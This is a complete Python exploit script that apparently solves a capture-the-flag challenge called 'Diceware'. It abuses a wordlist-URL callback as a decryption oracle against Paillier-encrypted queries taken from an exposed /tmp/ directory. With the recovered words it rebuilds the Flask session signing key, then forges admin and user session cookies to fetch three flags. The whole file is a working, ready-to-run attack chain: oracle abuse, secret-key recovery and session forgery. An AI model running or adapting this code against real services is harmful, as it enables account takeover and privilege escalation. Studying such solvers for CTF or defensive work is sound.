#!/usr/bin/env python3
"""
Diceware all-three-flags attack using saved Paillier PIR queries and a
chosen-response UTF-8 decryption oracle.

Requirements: Python 3.9+, requests, public/VPN-reachable HTTP callback to this
process's TCP port. The challenge web service must be able to connect back.

Example (while the challenge instance is live and your VPN is connected):
  python3 -u diceware_all_flags.py CHALLENGE_HOST --callback http://YOUR_VPN_IP:9099
  python3 diceware_all_flags.py --selftest

This script does not need Rust/Cargo or any special Python crypto library.
"""
import argparse
import base64
import hashlib
import hmac
import html
import itertools
import json
import math
import re
import secrets
import sys
import threading
import time
import uuid
import zipfile
from dataclasses import dataclass
from datetime import datetime, timezone
from email.utils import parsedate_to_datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import requests

PIR_MIME = 'X-Application-Private-Information-Retrieval-Response'
QRE = re.compile(r'([A-Za-z0-9]{8}\.query)')
FRE = re.compile(r'PP\{[^}\r\n]+\}')


def varenc(x):
    assert x >= 0
    out = bytearray()
    while x > 127:
        out.append((x & 127) | 128)
        x >>= 7
    out.append(x)
    return bytes(out)


class Reader:
    def __init__(self, data):
        self.data = data
        self.at = 0

    def var(self):
        v = 0
        for i in range(10):
            if self.at >= len(self.data):
                raise ValueError('Truncated postcard varint')
            b = self.data[self.at]
            self.at += 1
            v |= (b & 127) << (7 * i)
            if not b & 128:
                return v
        raise ValueError('Malformed varint')

    def big(self):
        # num-bigint 0.5 serde uses a portable little-endian Vec<u32>.
        count = self.var()
        if count > 500:
            raise ValueError('Unreasonable bigint length')
        return sum(self.var() << (32*i) for i in range(count))


def bigenc(x):
    assert x >= 0
    d = []
    while x:
        d.append(x & ((1 << 32)-1))
        x >>= 32
    return varenc(len(d)) + b''.join(varenc(v) for v in d)


def parse_query(buf):
    rd = Reader(buf)
    n = rd.big()
    outer = rd.var()
    if not 0 <= outer <= 16:
        raise ValueError('Bad selector count')
    sel = []
    for _ in range(outer):
        count = rd.var()
        if count > 10000:
            raise ValueError('Selector too long')
        sel.append([rd.big() for _ in range(count)])
    if rd.at != len(buf):
        raise ValueError(f'Trailing query data: {len(buf)-rd.at} bytes')
    return n, sel


def encode_response(cts):
    # Rust enum Response::Ok has postcard variant tag 0.
    return b'\x00' + varenc(len(cts)) + b''.join(bigenc(c) for c in cts)


def wrap_ct(n, ct):
    # Rust Client::decode first decrypts 8 ciphertexts, then pairs/compose/
    # decrypt three times to recover final plaintext. Wrap c three layers.
    n2 = n*n
    pieces = [ct]
    for _ in range(3):
        nxt = []
        for x in pieces:
            for part in (x % n, x // n):
                assert 0 <= part < n
                nxt.append((1 + n*part) % n2)  # Paillier encryption, r=1.
        pieces = nxt
    assert len(pieces) == 8
    return encode_response(pieces)


def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b'=')


def cookie_mac(secret, signed):
    k = hmac.new(secret.encode(), b'cookie-session', hashlib.sha1).digest()
    return b64u(hmac.new(k, signed, hashlib.sha1).digest()).decode()


def validates_cookie(secret, cookie):
    try:
        signed, sig = cookie.rsplit('.', 1)
        return hmac.compare_digest(cookie_mac(secret, signed.encode()), sig)
    except Exception:
        return False


def forge_session(secret, obj):
    payload = b64u(json.dumps(obj, separators=(',', ':'), ensure_ascii=False).encode())
    when = int(time.time())
    ts = b64u(when.to_bytes(max(1, (when.bit_length()+7)//8), 'big'))
    signed = payload + b'.' + ts
    return signed.decode() + '.' + cookie_mac(secret, signed)


def local_selftest():
    assert varenc(0) == b'\x00'
    for n in [0, 1, 0xFFFFFFFF, 2**255+7, 2**4095+1]:
        r = Reader(bigenc(n)); assert r.big() == n
    smalln = 61*53
    phi = 60*52
    n2 = smalln*smalln
    inv = pow(phi, -1, smalln)

    def dec(ct):
        r = pow(ct, phi, n2)
        assert r % smalln == 1, 'Invalid ciphertext'
        return (((r-1)//smalln)*inv) % smalln

    for bit in (0,1):
        ct = ((1+smalln*bit) * pow(7, smalln, n2)) % n2
        pkt = wrap_ct(smalln, pow(ct, 255, n2))
        rd = Reader(pkt)
        assert rd.var() == 0 and rd.var() == 8
        cs = [rd.big() for _ in range(8)]
        assert rd.at == len(pkt)
        pts = [dec(c) for c in cs]
        for _ in range(3):
            pts = [dec(pts[i] + smalln*pts[i+1]) for i in range(0,len(pts),2)]
        assert pts == [255*bit]
    print('[+] Offline Paillier/nested decode and Postcard serialization self-test: PASS')
    print('[+] Flask-compatible HMAC session forging helper ready.')
    # Ensure the session signer is compatible with the public itsdangerous implementation.
    try:
        from itsdangerous import URLSafeTimedSerializer
        secret='acid acorn acre acts afar affix'
        cookie=forge_session(secret, {'is_admin': True})
        ser=URLSafeTimedSerializer(secret,salt='cookie-session',
            signer_kwargs={'key_derivation':'hmac','digest_method':hashlib.sha1})
        assert ser.loads(cookie)=={'is_admin':True}
        assert validates_cookie(secret,ser.dumps({'user_name':'FlagUser'}))
        print('[+] itsdangerous compatibility test: PASS')
    except ImportError:
        print('[*] itsdangerous not installed; skipping independent cookie-format check.')


class CState:
    def __init__(self):
        self.lock = threading.Lock()
        self.jobs = {}

    def new(self, response):
        token = uuid.uuid4().hex
        with self.lock:
            self.jobs[token] = {'response': response, 'calls': 0, 'n': None, 'parse_error': None}
        return token

    def consume(self, token, body):
        with self.lock:
            job = self.jobs.get(token)
            if job is None:
                return b'\x01\x00'   # Response::Err(EmptyQuery)
            job['calls'] += 1
            if job['calls'] == 1:
                try:
                    n, sel = parse_query(body)
                    job['n'] = n
                    job['shape'] = tuple(len(x) for x in sel)
                except Exception as e:
                    job['parse_error'] = str(e)
                return job['response']
            return b'\x01\x00'

    def info(self, token):
        with self.lock:
            return dict(self.jobs[token])


class Handler(BaseHTTPRequestHandler):
    state = None

    def do_POST(self):
        length = int(self.headers.get('Content-Length', 0))
        if length > 1024*1024:
            self.send_error(413); return
        body = self.rfile.read(length)
        token = self.path.strip('/').split('?')[0]
        response = self.state.consume(token, body)
        self.send_response(200)
        self.send_header('Content-Type', PIR_MIME)
        self.send_header('Content-Length', str(len(response)))
        self.end_headers()
        self.wfile.write(response)

    def log_message(self, fmt, *args):
        pass


def fetch_archive(session, wl_url):
    r = session.get(wl_url + '/tmp/', timeout=20)
    r.raise_for_status()
    names = sorted(set(QRE.findall(html.unescape(r.text))))
    print(f'[+] Found {len(names)} retained PIR query files')
    data = []
    for idx, name in enumerate(names):
        rr = session.get(wl_url + '/tmp/' + name, timeout=15)
        if rr.status_code != 200:
            continue
        try:
            n, sel = parse_query(rr.content)
            if not (1800 <= n.bit_length() <= 2400 and len(sel) == 4 and all(len(x)==6 for x in sel)):
                continue
        except Exception:
            continue
        when = parsedate_to_datetime(rr.headers['Last-Modified']).timestamp() if rr.headers.get('Last-Modified') else 0
        data.append({'name': name, 'time': when, 'n': n, 'sel': sel, 'listing_idx': idx})
    print(f'[+] {len(data)} valid full-size Paillier queries retained')
    return data


def request_oracle(state, session, web_url, callback, kind, resp, timeout):
    token = state.new(resp)
    word_url = callback.rstrip('/') + '/' + token
    if kind == 'admin':
        endpoint = '/_app_key'
        fields = {'wordlist': word_url}
    else:
        endpoint = '/reset_password'
        fields = {'username':'Warmup User', 'wordlist':word_url}
    err = None
    try:
        r = session.post(web_url+endpoint, data=fields, timeout=timeout, allow_redirects=False)
        status = r.status_code
    except requests.RequestException as e:
        status = None
        err = str(e)
    result = state.info(token)
    if err and result['calls'] == 0:
        raise RuntimeError(f'Callback not reached or request timed out: {err}')
    return status, result


def probe_key(state, session, web_url, callback, timeout):
    status, result = request_oracle(state, session, web_url, callback, 'admin', b'\x01\x00', timeout)
    print(f'[+] Callback probe: {result["calls"]} connections, app HTTP {status}')
    if not result['calls']:
        raise RuntimeError('Target could not reach the callback URL; use your VPN IP or an external HTTP tunnel.')
    if result['n'] is None:
        raise RuntimeError(f'Cannot parse callback query: {result["parse_error"]}')
    print(f'[+] Admin public modulus: {result["n"].bit_length()} bits, shape={result["shape"]}')
    return result['n']


def load_progress(path, keyhash):
    try:
        with open(path,'r') as f:
            obj=json.load(f)
        if obj.get('keyhash')==keyhash and isinstance(obj.get('bits'),dict):
            return obj['bits']
        print('[!] Prior progress belongs to another admin key; starting fresh')
    except (OSError,ValueError):
        pass
    return {}


def save_progress(path, keyhash, bits):
    tmp=path+'.tmp'
    with open(tmp,'w') as f:
        json.dump({'keyhash':keyhash,'bits':bits},f,indent=2,sort_keys=True)
    import os
    os.replace(tmp,path)


def calibrate_oracle(state,session,web_url,callback,n,timeout):
    n2=n*n
    for expected,plain in [(2,0),(1,255)]:
        ciphertext=(1+n*plain)%n2
        resp=wrap_ct(n,ciphertext)
        status,result=request_oracle(state,session,web_url,callback,'admin',resp,timeout)
        print(f'[+] Calibration with plaintext {plain}: callbacks={result["calls"]}, HTTP={status}')
        if status != 500 or result.get('n')!=n or result['calls']!=expected:
            raise RuntimeError('Oracle calibration failed; cannot trust bit recovery. '+repr(result))
    print('[+] Validated UTF-8 oracle: 0 => two callbacks; 0xff => one callback')


def recover_digits(state, session, web_url, callback, archive, timeout, bits=None, save=None):
    n = archive['n']; n2=n*n
    bits = bits if bits is not None else {}
    digits=[]
    for stage, selector in enumerate(archive['sel']):
        number=0
        for bit in range(3):
            progress_key=f'{archive["name"]}/{stage}/{bit}'
            if progress_key in bits:
                b=bits[progress_key]
                number |= b << bit
                print(f'      stage {stage} bit {bit}: {b} (from saved progress)',flush=True)
                continue
            group = [ct for i,ct in enumerate(selector) if i & (1<<bit)]
            combined = math.prod(group) % n2
            # Decrypts to 0 for no selected ciphertext, 0xFF otherwise.
            response = wrap_ct(n, pow(combined, 255, n2))
            status, result = request_oracle(state, session, web_url, callback, 'admin', response, timeout)
            count=result['calls']
            if count == 0:
                raise RuntimeError('No callback received. Lost connection to target.')
            if status != 500 or count > 2 or result.get('n')!=n:
                raise RuntimeError(f'Unexpected callback state: {result}; possible concurrent request or key change')
            # valid UTF8 for 0 -> second lookup; invalid 0xff -> abort after one.
            b = 0 if count >= 2 else 1
            number |= b << bit
            bits[progress_key]=b
            if save: save()
            print(f'      stage {stage} bit {bit}: {b} (callbacks={count}, HTTP={status})', flush=True)
        if number > 5:
            raise RuntimeError(f'Invalid recovered die value {number} at stage {stage}. Check oracle.')
        digits.append(number)
    return digits


def read_wordlist(session, wordlist_url, zip_path=None):
    # No local challenge ZIP required. The original EFF wordlist is publicly served.
    try:
        r = session.get(wordlist_url + '/eff_short_wordlist_1.txt', timeout=20)
        r.raise_for_status()
        words = r.text.splitlines()
        if len(words) != 1296 or words[0] != 'acid' or words[-1] != 'zoom':
            raise RuntimeError('Unexpected remote wordlist contents')
        print('[+] Loaded the 1296 public EFF words directly from port 8080')
        return words
    except Exception as e:
        if not zip_path:
            raise RuntimeError(f'Cannot download public wordlist: {e}')
        with zipfile.ZipFile(zip_path) as z:
            path = next(p for p in z.namelist() if p.endswith('/data/eff_short_wordlist_1.txt'))
            words = z.read(path).decode().splitlines()
            if len(words)!=1296:
                raise RuntimeError('Invalid fallback wordlist')
            return words


def get_signed_cookie(session, web_url):
    uname = 'probe-' + secrets.token_hex(9)
    r = session.post(web_url + '/register', data={'username':uname, 'password':secrets.token_hex(16)},
                     allow_redirects=False, timeout=20)
    if not (300<=r.status_code<400):
        raise RuntimeError(f'Registration request failed with HTTP {r.status_code}')
    cookie = session.cookies.get('session')
    if not cookie:
        raise RuntimeError('Registered user but cannot find Flask signed session cookie')
    print('[+] Obtained an original signed Flask session cookie for offline key validation')
    return cookie


def find_secret(words, cookie):
    # One-second HTTP timestamps can scramble word order. Test permutations offline.
    checked=0
    for ordering in itertools.permutations(words):
        secret=' '.join(ordering)
        checked+=1
        if validates_cookie(secret, cookie):
            print(f'[+] Flask signing secret recovered and validated ({checked} permutations tested)')
            return secret
    return None


def flag_fetch(session, url, secret, sess_obj):
    # Explicit cookie dict (rather than the Session's original logged-in cookie).
    r = requests.get(url, cookies={'session':forge_session(secret, sess_obj)}, timeout=20)
    return r.status_code, FRE.findall(r.text), r.text[:500]


def main():
    parser=argparse.ArgumentParser(description='Diceware Paillier oracle full solver')
    parser.add_argument('host', nargs='?', help='Challenge host or IP address')
    parser.add_argument('--callback', help='URL the challenge service can reach, e.g. http://YOUR_VPN_IP:9099')
    parser.add_argument('--listen', default='0.0.0.0')
    parser.add_argument('--port', type=int, default=9099)
    parser.add_argument('--word-port', type=int, default=8080)
    parser.add_argument('--web-port', type=int, default=8081)
    parser.add_argument('--timeout', type=int, default=120)
    parser.add_argument('--zip', dest='zip_file', default=None, help='Optional fallback challenge ZIP if port 8080 wordlist GET fails')
    parser.add_argument('--progress', default='diceware_progress.json', help='Save per-bit progress, supporting resume after interruption')
    parser.add_argument('--selftest', action='store_true')
    args=parser.parse_args()
    if args.selftest:
        local_selftest();return
    if not args.host:
        parser.error('host is required unless --selftest is used')
    if not args.callback:
        parser.error('--callback is required; the challenge web app must reach your temporary HTTP server')
    wl_url=f'http://{args.host}:{args.word_port}'
    web_url=f'http://{args.host}:{args.web_port}'
    sess=requests.Session()
    try:
        words=read_wordlist(sess, wl_url, args.zip_file)
        print('[*] Downloading startup PIR ciphertexts from wordlist temporary directory...')
        archives=fetch_archive(sess,wl_url)
        if not archives:
            raise RuntimeError('No valid archived queries: server may not expose /tmp/')
        state=CState(); Handler.state=state
        server=ThreadingHTTPServer((args.listen,args.port),Handler)
        threading.Thread(target=server.serve_forever,daemon=True).start()
        print(f'[+] Listening on {args.listen}:{args.port} (callback advertised as {args.callback})')
        admin_n=probe_key(state,sess,web_url,args.callback,args.timeout)
        admins=[x for x in archives if x['n']==admin_n]
        admins.sort(key=lambda x:(x['time'],x['listing_idx']))
        print(f'[+] Found {len(admins)} archived admin queries')
        print('[+] Admin query names:', ', '.join(x['name'] for x in admins[:6]))
        keyhash=hashlib.sha256(str(admin_n).encode()).hexdigest()[:20]
        progress=load_progress(args.progress,keyhash)
        print(f'[+] Recovered bits already in {args.progress}: {len(progress)}')
        if len(admins)<6:
            raise RuntimeError('Fewer than six startup admin queries; cannot recover all six words')
        if len(admins)>6:
            print('[!] More than six admin queries exist. Trying oldest six; may include historical extra requests.')
        admins=admins[:6]
        cookie=get_signed_cookie(sess,web_url)
        calibrate_oracle(state,sess,web_url,args.callback,admin_n,args.timeout)
        found_words=[]
        for pos, q in enumerate(admins,1):
            print(f'[*] Recovering original admin word {pos}/6 from {q["name"]} ...',flush=True)
            digits=recover_digits(state,sess,web_url,args.callback,q,args.timeout,
                progress,lambda:save_progress(args.progress,keyhash,progress))
            ix=0
            for d in digits:ix=ix*6+d
            word=words[ix]
            print(f'[+] ARCHIVE {q["name"]}: dice={digits}, index={ix}, word={word!r}',flush=True)
            found_words.append(word)
        secret=find_secret(found_words,cookie)
        if secret is None:
            print('[-] None of the 720 word orders matches the server cookie. Check archived query selection.')
            print('[*] Recovered words:',repr(found_words))
            return 2
        # SECRET_KEY is sensitive but useful to the player for independent validation.
        print('[+] Verified Flask signing key: '+repr(secret),flush=True)
        recovered = {}
        for label,path,fields in [
            ('ADMIN', '/flag', {'is_admin':True}),
            ('USER', '/', {'user_name':'FlagUser'}),
            ('WARMUP', '/', {'user_name':'Warmup User'})
        ]:
            status,flags,body=flag_fetch(sess,web_url+path,secret,fields)
            print(f'[{label}] HTTP {status}')
            if status == 200 and flags:
                recovered[label] = flags
                for flag in flags: print(f'[{label} FLAG] {flag}')
            else:
                print(f'[{label}] No PP{{...}} flag in response: {body!r}')
        if len(recovered) != 3:
            print('[ERROR] One or more flags could not be verified; returning nonzero status')
            return 3
        print('[+] All three flags verified against the requested service')
        return 0
    except (RuntimeError,requests.RequestException,OSError,ValueError,zipfile.BadZipFile) as e:
        print('[ERROR]',e)
        return 1


if __name__ == '__main__':
    sys.exit(main())
